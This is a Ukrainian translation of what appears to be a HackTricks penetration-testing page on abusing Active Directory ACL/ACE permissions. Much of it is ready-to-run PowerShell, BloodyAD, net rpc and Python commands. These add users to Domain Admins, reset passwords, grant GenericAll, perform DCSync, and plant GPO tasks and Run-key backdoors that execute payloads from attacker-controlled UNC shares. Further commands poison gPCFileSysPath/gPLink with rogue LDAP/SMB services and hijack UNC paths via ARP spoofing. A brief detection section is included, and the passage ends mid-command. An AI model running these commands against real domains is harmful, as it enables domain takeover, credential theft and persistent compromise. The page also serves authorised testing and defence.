# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Зловживання ACL/ACE в Active Directory

{{#include ../../../banners/hacktricks-training.md}}

**Ця сторінка здебільшого містить огляд методів із** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **та** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Щоб дізнатися більше, перегляньте оригінальні статті.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Про зловживання ACL для видалених об’єктів і відновлення облікових записів див. [Відновлення об’єктів із кошика Active Directory](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Права GenericAll для користувача**

Цей привілей надає зловмиснику повний контроль над цільовим обліковим записом користувача. Після підтвердження прав `GenericAll` за допомогою команди `Get-ObjectAcl` зловмисник може:

- **Змінити пароль цільового користувача**: за допомогою `net user <username> <password> /domain` зловмисник може скинути пароль користувача.
- У Linux це також можна зробити через SAMR за допомогою Samba `net rpc`:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Якщо обліковий запис вимкнено, очистити прапорець UAC**: `GenericAll` дає змогу редагувати `userAccountControl`. У Linux BloodyAD може зняти прапорець `ACCOUNTDISABLE`:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Цільовий Kerberoasting**: призначте обліковому запису користувача SPN, щоб зробити його вразливим до Kerberoasting, а потім скористайтеся Rubeus і targetedKerberoast.py, щоб отримати хеші квитка видачі квитків (TGT) і спробувати їх зламати.

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **Цільовий ASREPRoasting**: вимкніть попередню автентифікацію для користувача, зробивши його обліковий запис уразливим до ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Тіньові облікові дані / посилання на ключові облікові дані**: маючи `GenericAll` для користувача, можна додати облікові дані на основі сертифіката й автентифікуватися від його імені, не змінюючи пароль. Див.:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Права GenericAll для групи**

Цей привілей дає зловмиснику змогу змінювати членство в групах, якщо він має права `GenericAll` для такої групи, як `Domain Admins`. Визначивши розрізнене ім’я групи за допомогою `Get-NetGroup`, зловмисник може:

- **Додати себе до групи Domain Admins**: це можна зробити безпосередніми командами або за допомогою таких модулів, як Active Directory чи PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- У Linux також можна скористатися BloodyAD, щоб додати себе до довільних груп, якщо маєте права GenericAll/Write на членство в них. Якщо цільова група вкладена в «Remote Management Users», ви одразу отримаєте доступ до WinRM на хостах, які використовують цю групу:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write для комп’ютера/користувача**

Наявність цих привілеїв для об’єкта комп’ютера або облікового запису користувача дає змогу:

- **Обмежене делегування на основі ресурсів Kerberos**: дає змогу захопити контроль над об’єктом комп’ютера.
- **Тіньові облікові дані**: використайте цю техніку, щоб видати себе за комп’ютер або користувача, зловживаючи привілеями для створення тіньових облікових даних.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Переміщення об’єкта в OU із успадкованими дозволами

Шлях атаки може поєднувати **права на переміщення облікового запису** з **правами на запис, успадкованими від цільового OU**, навіть якщо спочатку жоден із принципалів не може змінювати конфіденційні атрибути облікового запису. Перевірте дозволи на переміщення вихідного об’єкта та `CreateChild` у місці призначення, перемістіть об’єкт, а потім повторно перевірте його ефективний DACL. Наприклад, `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` у powerview.py переміщує користувача; після цього контрольована група з успадкованим `GenericWrite` для цього OU може додати [тіньові облікові дані](shadow-credentials.md). Саме переміщення не створює успадкованих прав.<sup>[[18]](#references)</sup>

Якщо у вас є `GenericAll` для OU, але немає відповідного успадкованого ACE, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` може додати такий ACE для дочірніх об’єктів. Окремо перевірте цільовий обліковий запис: **для облікових записів, захищених AdminSDHolder, успадкування вимкнено**, тому ACE для OU може впливати на звичайних користувачів, але не спрацьовувати для захищеного користувача. Див. [AdminSDHolder і SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Існує окремий шлях зловживання: привілейований сценарій планового очищення вибирає OU на основі ACE, на які може впливати зловмисник, а потім виконує для їхніх дочірніх об’єктів `Set-ADObject -Clear adminCount` **і** `$acl.SetAccessRuleProtection($False, $False)`. Якщо ви можете змінювати DACL OU, надайте групі, яку перевіряє сценарій, необхідний ACE з правом `ExtendedRight` або `GenericAll`; окремо перевірте, чи можете ви запустити завдання. Після цього привілейоване завдання може відновити успадкування для раніше захищеного облікового запису, що дасть змогу застосувати ACE для OU. Перевірте точний сценарій, дозвіл на запуск і результівний DACL; саме лише очищення `adminCount` не вмикає успадкування, а SDProp може знову захистити облікові записи, які залишаються в захищених групах.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty для групи**

Якщо користувач має права `WriteProperty` для всіх об’єктів певної групи (наприклад, `Domain Admins`), він може:

- **Додати себе до групи Domain Admins**: цього можна досягти, поєднавши команди `net user` і `Add-NetGroupUser`; цей метод дає змогу підвищити привілеї в домені.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (членство самого себе) для групи**

Цей привілей дає змогу зловмисникам додавати себе до певних груп, зокрема `Domain Admins`, за допомогою команд, що безпосередньо змінюють членство в групі. Наведена нижче послідовність команд дає змогу додати себе до групи:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (членство самого себе)**

Подібний привілей дає змогу зловмисникам безпосередньо додавати себе до груп, змінюючи властивості групи, якщо вони мають право `WriteProperty` для цих груп. Перевірити й використати цей привілей можна за допомогою:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

Наявність права `ExtendedRight` для користувача щодо `User-Force-Change-Password` дає змогу скинути пароль, не знаючи поточного. Перевірити це право та скористатися ним можна через PowerShell або інші інструменти командного рядка; доступно кілька способів скинути пароль користувача, зокрема в інтерактивному сеансі або за допомогою однорядкової команди в неінтерактивному середовищі. Команди варіюються від простих викликів PowerShell до використання `rpcclient` у Linux, що демонструє різноманітність векторів атаки.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner для групи**

Якщо зловмисник виявить, що має право `WriteOwner` щодо групи, він може змінити власника групи на себе. Це особливо небезпечно, якщо йдеться про групу `Domain Admins`, оскільки зміна власника дає ширший контроль над атрибутами групи та її членством. Процес передбачає визначення потрібного об’єкта за допомогою `Get-ObjectAcl`, а потім використання `Set-DomainObjectOwner`, щоб змінити власника, указавши SID або ім’я.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite для користувача**

Цей дозвіл дає зловмиснику змогу змінювати властивості користувача. Зокрема, маючи доступ `GenericWrite`, зловмисник може змінити шлях до сценарію входу користувача, щоб під час входу користувача запустився шкідливий сценарій. Для цього за допомогою команди `Set-ADObject` властивість `scriptpath` цільового користувача змінюють так, щоб вона вказувала на сценарій зловмисника.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Може бути достатньо вужчого права ACE `WriteProperty`, обмеженого атрибутом [`scriptPath` користувача](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e); право `GenericWrite` не потрібне. Поєднайте це право на атрибут із доступним для запису сценарієм у дереві `SYSVOL\<domain>\scripts` домену або `NETLOGON`, а потім оцініть, чи ймовірно, що цільовий користувач увійде в систему й запустить сценарій. Сценарій запускається під обліковим записом цього користувача під час входу. Окремо перевірте ефективні ACL Active Directory та файлів/спільних ресурсів: наявність відповідного ACE Allow або доступного для запису каталогу сама по собі не підтверджує повний ланцюжок.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite для групи**

Маючи це право, зловмисники можуть змінювати склад груп, наприклад додавати до певних груп себе або інших користувачів. Для цього створюють об’єкт облікових даних, використовують його для додавання користувачів до групи або вилучення їх із неї, а потім перевіряють зміни членства за допомогою команд PowerShell.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- У Linux за допомогою Samba `net` можна додавати учасників до групи або вилучати їх, якщо ви маєте право `GenericWrite` для цієї групи (корисно, коли PowerShell/RSAT недоступні):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Володіння об’єктом AD і наявність для нього права `WriteDACL` дають зловмиснику змогу надати собі право `GenericAll` для цього об’єкта. Це робиться за допомогою маніпуляцій з ADSI, що дає змогу повністю контролювати об’єкт і змінювати його членство в групах. Однак спроби використати ці права за допомогою командлетів модуля Active Directory `Set-Acl` / `Get-Acl` мають обмеження.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Швидке захоплення контролю через WriteDACL/WriteOwner (PowerView)

Якщо ви маєте права `WriteOwner` і `WriteDacl` для облікового запису користувача або служби, за допомогою PowerView можна отримати повний контроль і скинути його пароль, не знаючи старого:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Якщо у вас є лише право `WriteOwner`, спершу може знадобитися змінити власника на себе:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Після скидання пароля перевірте доступ за допомогою будь-якого протоколу (SMB/LDAP/RDP/WinRM).

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Реплікація домену (DCSync)**

Атака DCSync використовує певні дозволи на реплікацію в домені, щоб імітувати контролер домену й синхронізувати дані, зокрема облікові дані користувачів. Для цієї потужної техніки потрібні такі дозволи, як `DS-Replication-Get-Changes`, що дає зловмисникам змогу отримувати конфіденційну інформацію із середовища AD без прямого доступу до контролера домену.<sup>[[5]](#references)</sup> [**Докладніше про атаку DCSync.**](../dcsync.md)

## Делегування GPO <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Делегування GPO

Делегований доступ для керування об’єктами групової політики (GPO) може становити значний ризик для безпеки. Наприклад, якщо користувачеві, як-от `offense\spotless`, делеговано права на керування GPO, він може мати такі привілеї, як **WriteProperty**, **WriteDacl** і **WriteOwner**. Цими дозволами можна зловживати зі зловмисною метою, що виявляється за допомогою PowerView: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Перелік дозволів GPO

Щоб виявити неправильно налаштовані GPO, можна послідовно запускати командлети PowerSploit. Це дає змогу знаходити GPO, якими певний користувач має право керувати: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Комп’ютери, до яких застосовано певну політику**: можна визначити, до яких комп’ютерів застосовується конкретна GPO, що допомагає оцінити потенційний масштаб впливу. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Політики, застосовані до певного комп’ютера**: щоб дізнатися, які політики застосовано до конкретного комп’ютера, можна використовувати такі команди, як `Get-DomainGPO`.

**Підрозділи OU, до яких застосовано певну політику**: визначити організаційні підрозділи (OU), на які впливає певна політика, можна за допомогою `Get-DomainOU`.

Для переліку GPO та пошуку проблем у них також можна скористатися інструментом [**GPOHound**](https://github.com/cogiceo/GPOHound).

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Зловживання GPO — New-GPOImmediateTask

Неправильно налаштовані GPO можна використати для виконання коду, наприклад, створивши негайне заплановане завдання. Це можна зробити, щоб додати користувача до локальної групи адміністраторів на вразливих комп’ютерах і значно підвищити його привілеї:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Модуль GroupPolicy — зловживання GPO

За наявності встановленого модуля GroupPolicy можна створювати й пов’язувати нові GPO, а також задавати параметри, наприклад значення реєстру, щоб запускати бекдори на вразливих комп’ютерах. Для цього потрібно оновити GPO, а користувач має ввійти на комп’ютер, щоб виконання відбулося:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse — зловживання GPO

SharpGPOAbuse дає змогу зловживати наявними GPO, додаючи завдання або змінюючи параметри без створення нових GPO. Цей інструмент потребує змінення наявних GPO або створення нових за допомогою засобів RSAT перед застосуванням змін:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Примусове оновлення політики

Зазвичай GPO оновлюються приблизно кожні 90 хвилин. Щоб пришвидшити цей процес, особливо після внесення змін, на цільовому комп’ютері можна виконати команду `gpupdate /force`, щоб примусово оновити політику негайно. Ця команда гарантує, що всі зміни GPO буде застосовано, не чекаючи наступного циклу автоматичного оновлення.

### <span class="translation-source-anchor" id="under-the-hood"></span>Що відбувається «під капотом»

Перевіривши заплановані завдання для певної GPO, наприклад `Misconfigured Policy`, можна підтвердити додавання таких завдань, як `evilTask`. Ці завдання створюються за допомогою скриптів або інструментів командного рядка, призначених для зміни поведінки системи чи підвищення привілеїв.

Структура завдання, показана у файлі конфігурації XML, створеному командою `New-GPOImmediateTask`, визначає параметри запланованого завдання, зокрема команду для виконання та її тригери. Цей файл показує, як заплановані завдання визначаються та керуються в межах GPO, і дає змогу виконувати довільні команди або скрипти в межах застосування політики.

### <span class="translation-source-anchor" id="users-and-groups"></span>Користувачі та групи

GPO також дають змогу змінювати членство користувачів і груп у цільових системах. Безпосередньо редагуючи файли політик Users and Groups, зловмисники можуть додавати користувачів до привілейованих груп, як-от локальної групи `administrators`. Це можливо завдяки делегуванню дозволів на керування GPO, що дає змогу змінювати файли політик і додавати нових користувачів або змінювати членство в групах.

У XML-файлі конфігурації Users and Groups описано, як застосовуються ці зміни. Додавши до нього записи, можна надати певним користувачам підвищені привілеї в усіх заторкнутих системах. Цей метод дає змогу безпосередньо підвищити привілеї шляхом маніпуляцій із GPO.

Для параметрів безпеки, як-от членство в локальних групах і права користувачів, також перевірте застосований шаблон GPO за шляхом `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` і ACL каталогу `SecEdit`. Каталог або файл із доступом на запис — це привід для подальшої перевірки: можливість фактичного внесення змін залежить від ефективного доступу до спільного ресурсу SYSVOL, заборон і успадкованих ACL, дозволів контейнера групової політики, області дії політики та її оновлення на клієнті. Саме лише членство в групі з назвою «GPO Managers» не підтверджує наявності прав на редагування. [У документації Microsoft описано цей шлях до шаблону та розділення контейнера групової політики й шаблону.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Крім того, можна розглянути й інші методи виконання коду або збереження присутності в системі, як-от використання сценаріїв входу/виходу, зміна ключів реєстру для автоматичного запуску, встановлення програмного забезпечення з файлів .msi або редагування конфігурацій служб. Ці методи дають змогу різними способами зберігати доступ і контролювати цільові системи, зловживаючи GPO.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Перенаправлення отримання GPC/GPT на автентифіковані шахрайські служби

GPO складається з контейнера групової політики **(GPC)** в LDAP, що містить метадані, і шаблону групової політики **(GPT)** із файлами політик, розміщеними на SMB. Під час оновлення клієнт переходить за `gPLink` контейнера, зчитує вказаний GPC і його `gPCFileSysPath`, а потім завантажує GPT із цього шляху UNC. Отже, доступ на запис до самого GPC або до `gPLink` підрозділу OU, сайту чи домену можна використати для виконання політик із привілеями.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Отруєння `gPCFileSysPath` за допомогою GPOddity

Якщо контрольований суб’єкт може записувати в цільовий GPC (безпосередньо або через **NTLM-ретрансляцію до LDAP**), замініть `gPCFileSysPath` на шлях UNC, розміщений на сервері зловмисника. [GPOddity](https://github.com/synacktiv/GPOddity) автоматизує зміну в LDAP і надає шкідливий GPT із файлами політик на основі модулів або негайним завданням, яке клієнт групової політики виконує від імені `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Анонімного SMB-ресурсу або ресурсу, що не перевіряє облікові дані, недостатньо для сучасних клієнтів Windows: SMB Secure Negotiate вимагає підтвердження успішної автентифікації, тож шахрайська служба має перевірити доменне посвідчення, обчислити ключ сеансу SMB і правильно підписувати відповіді. У вбудованому режимі налаштуйте GPOddity за допомогою контрольованого облікового запису комп’ютера та його ключа служби, а потім виберіть корисне навантаження для комп’ютера або користувача в розділі `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Особливий випадок із GPO користувача:** після MS16-072 Windows і далі створює два сеанси SMB2 у **тому самому TCP-з’єднанні**: сеанс користувача зчитує `GPT.INI`, а потім сеанс облікового запису комп’ютера зчитує ефективну конфігурацію, наприклад `ScheduledTasks.xml`. Тому шахрайський сервер має індексувати стан автентифікації, ключі сеансу та ключі підпису за `SessionId` протоколу SMB2, а не лише за сокетом. Вбудована в GPOddity/OUned версія Scapy реалізує це за допомогою `SMBStreamSocketMultiplexing` і серверного компонента `SMBServer`, що підтримує мультиплексування; сервери Impacket/Scapy з одним сеансом натомість повторно використовують неправильний стан підпису й не працюють із політиками користувачів.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Отруєння `gPLink` за допомогою OUned

Маючи `WriteGPLink`, `GenericWrite` або рівнозначний контроль над OU, сайтом чи доменом, зловмисник може додати посилання на GPC DN, що обслуговується контрольованим зловмисником LDAP-вузлом. Цей метод уперше представив Петрос Кутрумпіс; [OUned](https://github.com/synacktiv/OUned) автоматизує запис у LDAP і ланцюжок зі шкідливими GPC/GPT.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

Жертва спочатку автентифікується на шахрайському LDAP-сервісі й отримує GPC, у якому `gPCFileSysPath` вказує на шахрайський SMB-сервіс; потім вона автентифікується на SMB і застосовує наданий GPT. Отже, OUned потрібен обліковий запис із LDAP SPN, обліковий запис комп’ютера з HOST SPN для SMB (той самий обліковий запис комп’ютера може відповідати обом вимогам), а також DNS-резолюція або зворотне перенаправлення, що спрямовує порти 389 і 445 на хост оператора.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

Вбудований LDAP-сервер Scapy в OUned перевіряє Kerberos/SPNEGO за допомогою справжнього ключа контрольованої служби й надає довільні дані GPC із JSON. Порожній ключ JSON моделює rootDSE, префікси `base64:` позначають двійкові значення, а сервер підтримує операції add/delete/modify/search і пошук `BASE`, `LEVEL` та `SUBTREE`; він може узгодити відсутність захисту, цілісність або конфіденційність. Завдяки цьому сервіс можна повторно використовувати, коли інший компонент Windows переходить за контрольованим зловмисником посиланням LDAP, але вимагає автентифікованого LDAP.<sup>[[15]](#references)</sup>

Не вважайте, що синхронізація пароля облікового запису з фіктивним доменом відтворює всі ключі Kerberos: RC4 обчислюється з пароля, тоді як AES string-to-key також використовує сіль, похідну від імені хоста/домену суб’єкта. Передавання фактичного ключа AES облікового запису до `KerberosSSP` дає змогу уникнути примусового використання RC4, яке вимагало б виявної зміни самостійно записуваного атрибута облікового запису комп’ютера `msDS-SupportedEncryptionTypes`.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Орієнтири для виявлення

Пов’язуйте зміни `gPCFileSysPath` або `gPLink` зі змінами версій GPO та появою XML-файлів Immediate/Scheduled Task. Розслідуйте посилання на неочікувані контексти іменування, UNC-хости поза затвердженим набором DC/SYSVOL, DNS-записи, що перенаправляють імена облікових записів комп’ютерів, квитки служб LDAP/CIFS для незвичних облікових записів комп’ютерів, а також зміни `msDS-SupportedEncryptionTypes`, що вмикають RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Зв’язування GPO сайту між доменами з дочірнього DC

Об’єкти сайтів AD зберігаються в контексті іменування Configuration на рівні всього лісу, а не в OU домену. Якщо ви контролюєте **SYSTEM на доступному для запису DC дочірнього домену**, ви можете записати `gPLink` сайту через локальну репліку Configuration цього DC. Тоді GPO, розміщений у дочірньому домені, може охопити комп’ютери в інших доменах, що належать до цього сайту, зокрема DC кореневого домену. Для цього не потрібно інжектувати SID через довірчі відносини. Це відрізняється від наявності делегованого ACE `WriteGPLink` на сайті: одного лише токена адміністратора дочірнього домену недостатньо для потрібного контексту безпеки.<sup>[[19]](#references)[[20]](#references)</sup>

Визначте сайт цільового DC за допомогою `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Підготуйте GPO дочірнього домену з дією на **рівні комп’ютера** , наприклад завданням Immediate Task, описаним [вище](#abuse-gpo---new-gpoimmediatetask). GroupPolicyBackdoor може додати завдання з фільтром за іменем комп’ютера, обмеживши перелік хостів сайту, на яких воно запускатиметься.<sup>[[20]](#references)[[22]](#references)</sup> Переконайтеся, що цільовий комп’ютер має права **Читання** та **Застосування групової політики** для GPO дочірнього домену й може отримати доступ до його GPC/GPT через LDAP і SMB.<sup>[[20]](#references)[[24]](#references)</sup>

У командній оболонці, запущеній від імені SYSTEM **на дочірньому DC**, передайте `New-GPLink` цей самий DC за допомогою параметра `-Server`. Без цього перевизначення командлет може звернутися до іншого DC, де локальний SID SYSTEM дочірнього DC не надає права на запис у сайт. Укажіть `-Domain`, щоб командлет знаходив GPO у дочірньому домені.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Дочекайтеся реплікації розділу Configuration і оновлення політики, а потім перевірте **результуючу політику на цільовому DC**, а не лише значення `gPLink`. Шлях не спрацює, якщо ціль не має доступу до GPO дочірнього домену або відфільтрована. Щоб дізнатися більше про контекст межі довіри, див. [підвищення привілеїв у лісі доменів](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + перехоплення UNC-шляху (ARP-спуфінг)

Наявність `WriteGPLink` для OU/домену дає змогу змінити атрибут `gPLink` цільового контейнера й **примусово застосувати наявну GPO** , не редагуючи саму GPO. Це стає цікавим, коли зв’язана GPO вже посилається на віддалений вміст через **UNC-шляхи** (`\\HOST\share\...`), оскільки автентифіковані користувачі можуть читати **SYSVOL** і шукати в ньому політики, які можна повторно використати.<sup>[[11]](#references)</sup>

Загальна послідовність дій:

1. За допомогою BloodHound знайдіть суб’єкт із правом `WriteGPLink` для OU та перелічіть комп’ютери й користувачів у цій OU.
2. Створіть копію `SYSVOL` лише для читання й проаналізуйте GPO у пошуках **встановлення програмного забезпечення**, **зіставлень дисків** (`Drives.xml`) та **скриптів входу/запуску** , що містять UNC-шляхи.
3. Надавайте перевагу політикам, які вказують на **безпосереднє ім’я хоста** (наприклад, `\\DC02\share\pkg.msi`), а не на шляхи DFS/простору імен домену, оскільки шляхи з іменем хоста легше перенаправити за допомогою спуфінгу L2.
4. Додайте GUID вибраної GPO до `gPLink` цільової OU, щоб комп’ютер-жертва обробив цю вже наявну політику.
5. У тому самому широкомовному домені виконайте ARP-спуфінг хоста UNC-шляху й прив’яжіть його IP-адресу локально (`ip addr add <target_ip>/32 dev <iface>`), щоб SMB-трафік жертви надходив на ваш хост.
6. Надайте очікуваний шлях/ім’я файлу через SMB-сервер зловмисника (наприклад, `smbserver.py`) і зачекайте на звичайне застосування політик.

Приклад збору даних із `SYSVOL` і зіставлення GPO:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Зв’яжіть наявну GPO із цільовою OU:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
